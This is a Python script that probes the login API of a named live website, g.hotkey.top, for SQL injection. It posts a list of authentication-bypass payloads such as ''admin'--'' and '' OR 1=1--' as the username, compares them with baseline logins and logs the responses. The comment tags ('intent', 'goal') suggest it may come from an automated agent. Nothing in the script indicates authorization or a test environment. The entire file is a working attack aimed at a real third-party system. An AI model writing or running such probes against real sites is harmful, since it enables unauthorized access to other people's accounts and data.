#!/usr/bin/env python3
# SQLi probe on g.hotkey.top login username oracle (intent 245619, goal 244432)
import json, time, urllib.request, urllib.error, os

BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUTF = 'sqli245619_out.txt'
_lines = []
_printed = [0]

def w(s):
    print(s, flush=True)
    _lines.append(s)
    try:
        open(OUTF, 'w').write("\n".join(_lines) + "\n")
    except Exception:
        pass

def call(method, path, data=None, timeout=25):
    h = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*', 'Origin': BASE,
         'Referer': BASE + '/', 'Content-Type': 'application/json'}
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(BASE + path, data=body, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read().decode('utf-8', 'replace')
            return r.status, b, time.time() - t0
    except urllib.error.HTTPError as e:
        try:
            b = e.read().decode('utf-8', 'replace')
        except Exception:
            b = ''
        return e.code, b, time.time() - t0
    except Exception as ex:
        return -1, 'ERR ' + repr(ex), time.time() - t0

def login(tag, username, password='x', extra=None):
    d = {'username': username, 'password': password}
    if extra:
        d.update(extra)
    st, b, dt = call('POST', '/api/login', d)
    w(f"[{tag}] user={username!r} pw={password!r} -> {st} ({dt:.2f}s) {b[:300]!r}")
    time.sleep(2.5)
    return st, b

def main():
    w("SQLI245619 START " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
    st, b, dt = call('GET', '/api/health')
    w(f"[health] {st} {b[:100]!r}")
    time.sleep(1.0)

    # baselines
    login('base_noexist', 'zz_qx_noexist_9911')
    login('base_admin', 'admin')
    login('base_supplier', 'supplier')
    login('base_empty', '')

    # SQLi payloads in username (password fixed 'x')
    payloads = [
        ("p_dashdash", "admin'--"),
        ("p_or11_a", "admin' OR '1'='1'--"),
        ("p_or11_b", "admin' OR 1=1--"),
        ("p_or11_c", "' OR '1'='1'--"),
        ("p_or11_d", "' OR 1=1--"),
        ("p_comment", "admin'/*"),
        ("p_and11", "admin' AND '1'='1"),
        ("p_dq", 'admin"--'),
        ("p_paren", "admin')--"),
        ("p_quote_only", "admin'"),
        ("p_or_true", "admin' OR 'a'='a"),
        ("p_or_false", "admin' AND '1'='2"),
        ("p_zz_or11", "zz_qx_noexist_9911' OR '1'='1'--"),
    ]
    for tag, u in payloads:
        login(tag, u)

    # if any payload differs from base (401), note; also do time-based once on a matching-looking payload
    w("SQLI245619 DONE " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))

if __name__ == '__main__':
    main()
